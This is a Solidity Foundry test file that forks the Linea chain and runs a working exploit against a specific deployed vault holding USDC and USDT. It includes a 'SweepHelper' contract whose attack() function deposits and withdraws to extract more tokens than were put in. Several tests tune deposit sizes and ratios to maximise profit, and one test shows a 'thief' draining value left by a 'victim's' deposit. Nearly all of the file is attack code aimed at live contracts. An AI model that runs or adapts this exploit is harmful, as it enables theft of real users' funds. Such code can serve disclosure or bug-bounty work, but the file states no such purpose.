// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
interface IERC20x { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); function transferFrom(address,address,uint256) external returns(bool); }
interface IPCLx {
    function deposit(uint256) external;
    function depositPair(uint256,uint256,bool) external;
    function withdrawAll() external returns (uint256);
    function withdrawPair(uint256,bool,uint256,uint256) external returns (uint256,uint256);
    function balanceOf(address,uint256) external view returns (uint256);
    function totalSupply(uint256) external view returns (uint256);
    function compoundShareRate() external view returns (uint256);
    function getAllPendingReward() external view returns (uint256);
}
interface IHypx { function getTotalAmounts() external view returns (uint256,uint256,uint128); function totalSharesIssued() external view returns (uint256); }

contract SweepHelper {
    function onERC1155Received(address, address, uint256, uint256, bytes calldata) external pure returns (bytes4) { return 0xf23a6e61; }
    function onERC1155BatchReceived(address, address, uint256[] calldata, uint256[] calldata, bytes calldata) external pure returns (bytes4) { return 0xbc197c81; }
    function supportsInterface(bytes4 interfaceId) external pure returns (bool) { return interfaceId == 0x01ffc9a7 || interfaceId == 0x4e2312e0; }
    address constant USDC = 0x176211869cA2b568f2A7D4EE941E073a821EE1ff;
    address constant USDT = 0xA219439258ca9da29E9Cc4cE5596924745e12B93;
    address constant PCL = 0x7811D7B33747F854cf918b9b64Ee4531944467C0;
    function attack(uint256 a0, uint256 a1, uint256 minProfit) external returns (uint256 out0, uint256 out1) {
        uint256 b0 = IERC20x(USDC).balanceOf(address(this));
        uint256 b1 = IERC20x(USDT).balanceOf(address(this));
        if (a0 > 0) require(IERC20x(USDC).transferFrom(msg.sender, address(this), a0));
        if (a1 > 0) require(IERC20x(USDT).transferFrom(msg.sender, address(this), a1));
        IERC20x(USDC).approve(PCL, type(uint256).max);
        IERC20x(USDT).approve(PCL, type(uint256).max);
        if (a0 == 0 || a1 == 0) {
            // single-token path uses deposit(uint256) of USDC only
            IPCLx(PCL).deposit(a0 > 0 ? a0 : a1);
            IPCLx(PCL).withdrawAll();
        } else {
            IPCLx(PCL).depositPair(a0, a1, true);
            uint256 sh = IPCLx(PCL).balanceOf(address(this), 1);
            require(sh > 1, "no shares");
            IPCLx(PCL).withdrawPair(sh - 1, true, 0, 0);
            IPCLx(PCL).withdrawAll();
        }
        out0 = IERC20x(USDC).balanceOf(address(this));
        out1 = IERC20x(USDT).balanceOf(address(this));
        require(out0 + out1 >= a0 + a1 + minProfit, "min profit");
        if (out0 > 0) IERC20x(USDC).transfer(msg.sender, out0);
        if (out1 > 0) IERC20x(USDT).transfer(msg.sender, out1);
    }
}

contract EX53Live2 is Test {
    uint256 constant PIN = 32957423;
    address constant ATK = address(0x1234567890AbcdEF1234567890aBcdef12345678);
    address constant USDC = 0x176211869cA2b568f2A7D4EE941E073a821EE1ff;
    address constant USDT = 0xA219439258ca9da29E9Cc4cE5596924745e12B93;
    address constant PCL = 0x7811D7B33747F854cf918b9b64Ee4531944467C0;
    address constant HYP = 0xEEea7dD3c998aFd9f298C041E4AA8A3c41b02A6C;

    function setUp() public { vm.createSelectFork("https://rpc.linea.build", PIN); }

    function runPair(uint256 a0,uint256 a1) internal returns (int256 delta, uint256 out0, uint256 out1) {
        uint256 snap=vm.snapshotState();
        deal(USDC,ATK,a0,false); deal(USDT,ATK,a1,false);
        vm.startPrank(ATK);
        IERC20x(USDC).approve(PCL,type(uint256).max); IERC20x(USDT).approve(PCL,type(uint256).max);
        (bool ok,)=PCL.call(abi.encodeWithSignature("depositPair(uint256,uint256,bool)",a0,a1,true));
        if(ok){
            uint256 sh=IPCLx(PCL).balanceOf(ATK,1);
            if(sh>1) PCL.call(abi.encodeWithSignature("withdrawPair(uint256,bool,uint256,uint256)",sh-1,true,0,0));
            PCL.call(abi.encodeWithSignature("withdrawAll()"));
            out0=IERC20x(USDC).balanceOf(ATK); out1=IERC20x(USDT).balanceOf(ATK);
            delta=int256(out0+out1)-int256(a0+a1);
        } else { delta=-888888888; }
        vm.stopPrank();
        vm.revertToState(snap);
    }

    function test_Pair5kFixed() public {
        uint256 a0=5000e6; uint256 a1=5000e6;
        (int256 d,uint256 u,uint256 t)=runPair(a0,a1);
        emit log_named_uint("finalUSDC",u); emit log_named_uint("finalUSDT",t);
        emit log_named_int("delta",d);
        assertGt(d,0);
    }

    function test_Under500Optimize() public {
        uint256[6] memory tot=[uint256(50e6),100e6,200e6,300e6,400e6,500e6];
        for(uint i;i<tot.length;i++){
            (int256 d,,)=runPair(tot[i]/2,tot[i]/2);
            emit log_named_uint("pair_total",tot[i]); emit log_named_int("  delta_50_50",d);
        }
        // ratios at $500 total
        (int256 d1,,)=runPair(50e6,450e6); emit log_named_int("500_e_50_450",d1);
        (int256 d2,,)=runPair(100e6,400e6); emit log_named_int("500_e_100_400",d2);
        (int256 d3,,)=runPair(150e6,350e6); emit log_named_int("500_e_150_350",d3);
        (int256 d4,,)=runPair(200e6,300e6); emit log_named_int("500_e_200_300",d4);
        (int256 d5,,)=runPair(250e6,250e6); emit log_named_int("500_e_250_250",d5);
        (int256 d6,,)=runPair(300e6,200e6); emit log_named_int("500_e_300_200",d6);
        (int256 d7,,)=runPair(400e6,100e6); emit log_named_int("500_e_400_100",d7);
        (int256 d8,,)=runPair(450e6,50e6); emit log_named_int("500_e_450_50",d8);
    }

    function test_MaxAsymptote() public {
        uint256[7] memory xs=[uint256(1e10),1e11,5e11,1e12,1e13,1e14,1e15];
        for(uint i;i<xs.length;i++){
            (int256 d,,)=runPair(xs[i],xs[i]);
            emit log_named_uint("X",xs[i]); emit log_named_int("  delta",d);
        }
    }

    function test_PostDepositState() public {
        uint256 a0=10000e6; uint256 a1=10000e6;
        deal(USDC,ATK,a0,false); deal(USDT,ATK,a1,false);
        vm.startPrank(ATK);
        IERC20x(USDC).approve(PCL,type(uint256).max); IERC20x(USDT).approve(PCL,type(uint256).max);
        IPCLx(PCL).depositPair(a0,a1,true);
        (uint256 h0,uint256 h1,)=IHypx(HYP).getTotalAmounts();
        emit log_named_uint("afterDep_pclUSDC",IERC20x(USDC).balanceOf(PCL));
        emit log_named_uint("afterDep_pclUSDT",IERC20x(USDT).balanceOf(PCL));
        emit log_named_uint("afterDep_hT0",h0); emit log_named_uint("afterDep_hT1",h1);
        emit log_named_uint("afterDep_hShares",IHypx(HYP).totalSharesIssued());
        emit log_named_uint("afterDep_pTS1",IPCLx(PCL).totalSupply(1));
        emit log_named_uint("afterDep_rate",IPCLx(PCL).compoundShareRate());
        emit log_named_uint("afterDep_pending",IPCLx(PCL).getAllPendingReward());
        vm.stopPrank();
    }

    function test_AtomicHelper() public {
        uint256 a0=1000e6; uint256 a1=1000e6;
        deal(USDC,ATK,a0,false); deal(USDT,ATK,a1,false);
        vm.startPrank(ATK);
        SweepHelper h=new SweepHelper();
        IERC20x(USDC).approve(address(h),type(uint256).max);
        IERC20x(USDT).approve(address(h),type(uint256).max);
        uint256 g0=gasleft();
        (uint256 o0,uint256 o1)=h.attack(a0,a1,1);
        uint256 g1=gasleft();
        vm.stopPrank();
        emit log_named_uint("helper_out0",o0); emit log_named_uint("helper_out1",o1);
        emit log_named_int("helper_delta",int256(o0+o1)-int256(a0+a1));
        emit log_named_uint("helper_gas",g0-g1);
    }

    function test_NegFrontRunTinyDeposit() public {
        uint256 snap=vm.snapshotState();
        address victim=address(0xBEEF);
        deal(USDC,victim,100_000,false);
        vm.startPrank(victim);
        IERC20x(USDC).approve(PCL,type(uint256).max);
        IPCLx(PCL).deposit(100_000);
        vm.stopPrank();
        uint256 pclUsdtAfterDep=IERC20x(USDT).balanceOf(PCL);
        address thief=address(0xCAFE);
        deal(USDC,thief,100_000,false);
        vm.startPrank(thief);
        IERC20x(USDC).approve(PCL,type(uint256).max);
        IPCLx(PCL).deposit(100_000);
        IPCLx(PCL).withdrawAll();
        vm.stopPrank();
        emit log_named_uint("pclUSDT_after_victim_deposit",pclUsdtAfterDep);
        emit log_named_uint("thief_usdc",IERC20x(USDC).balanceOf(thief));
        emit log_named_uint("thief_usdt",IERC20x(USDT).balanceOf(thief));
        emit log_named_uint("victim_usdc",IERC20x(USDC).balanceOf(victim));
        emit log_named_uint("victim_shares",IPCLx(PCL).balanceOf(victim,1));
        vm.revertToState(snap);
    }

    function test_Under500FineGrid() public {
        // asym: a0 tiny + a1 rest of 500
        (int256 d1,,)=runPair(100_000,499_900_000); emit log_named_int("a0_0.1_a1_499.9",d1);
        (int256 d2,,)=runPair(1_000_000,499_000_000); emit log_named_int("a0_1_a1_499",d2);
        (int256 d3,,)=runPair(5_000_000,495_000_000); emit log_named_int("a0_5_a1_495",d3);
        (int256 d4,,)=runPair(10_000_000,490_000_000); emit log_named_int("a0_10_a1_490",d4);
        (int256 d5,,)=runPair(20_000_000,480_000_000); emit log_named_int("a0_20_a1_480",d5);
        (int256 d6,,)=runPair(40_000_000,460_000_000); emit log_named_int("a0_40_a1_460",d6);
        (int256 d7,,)=runPair(60_000_000,440_000_000); emit log_named_int("a0_60_a1_440",d7);
        (int256 d8,,)=runPair(450_000_000,50_000_000); emit log_named_int("a0_450_a1_50",d8);
        (int256 d9,,)=runPair(490_000_000,10_000_000); emit log_named_int("a0_490_a1_10",d9);
        (int256 d10,,)=runPair(499_000_000,1_000_000); emit log_named_int("a0_499_a1_1",d10);
        // single-token max within 500
        uint256 snap=vm.snapshotState();
        deal(USDC,ATK,310_000_000,false);
        vm.startPrank(ATK);
        IERC20x(USDC).approve(PCL,type(uint256).max);
        IPCLx(PCL).deposit(310_000_000);
        IPCLx(PCL).withdrawAll();
        uint256 fin=IERC20x(USDC).balanceOf(ATK);
        vm.stopPrank();
        emit log_named_int("single_310",int256(fin)-int256(310_000_000));
        vm.revertToState(snap);
    }
    function test_AtomicHelper2() public {
        uint256 a0=1_000_000; uint256 a1=499_000_000;
        deal(USDC,ATK,a0,false); deal(USDT,ATK,a1,false);
        vm.startPrank(ATK);
        SweepHelper h=new SweepHelper();
        IERC20x(USDC).approve(address(h),type(uint256).max);
        IERC20x(USDT).approve(address(h),type(uint256).max);
        uint256 g0=gasleft();
        (uint256 o0,uint256 o1)=h.attack(a0,a1,1);
        uint256 g1=gasleft();
        vm.stopPrank();
        emit log_named_uint("helper_out0",o0); emit log_named_uint("helper_out1",o1);
        emit log_named_int("helper_delta",int256(o0+o1)-int256(a0+a1));
        emit log_named_uint("helper_gas",g0-g1);
    }
    function test_AsymMax() public {
        (int256 d1,,)=runPair(1_000_000,1e15); emit log_named_int("asym_1_1e15",d1);
        (int256 d2,,)=runPair(1e15,1_000_000); emit log_named_int("asym_1e15_1",d2);
        (int256 d3,,)=runPair(1e12,1e14); emit log_named_int("asym_1e12_1e14",d3);
        (int256 d4,,)=runPair(1e14,1e12); emit log_named_int("asym_1e14_1e12",d4);
    }

}
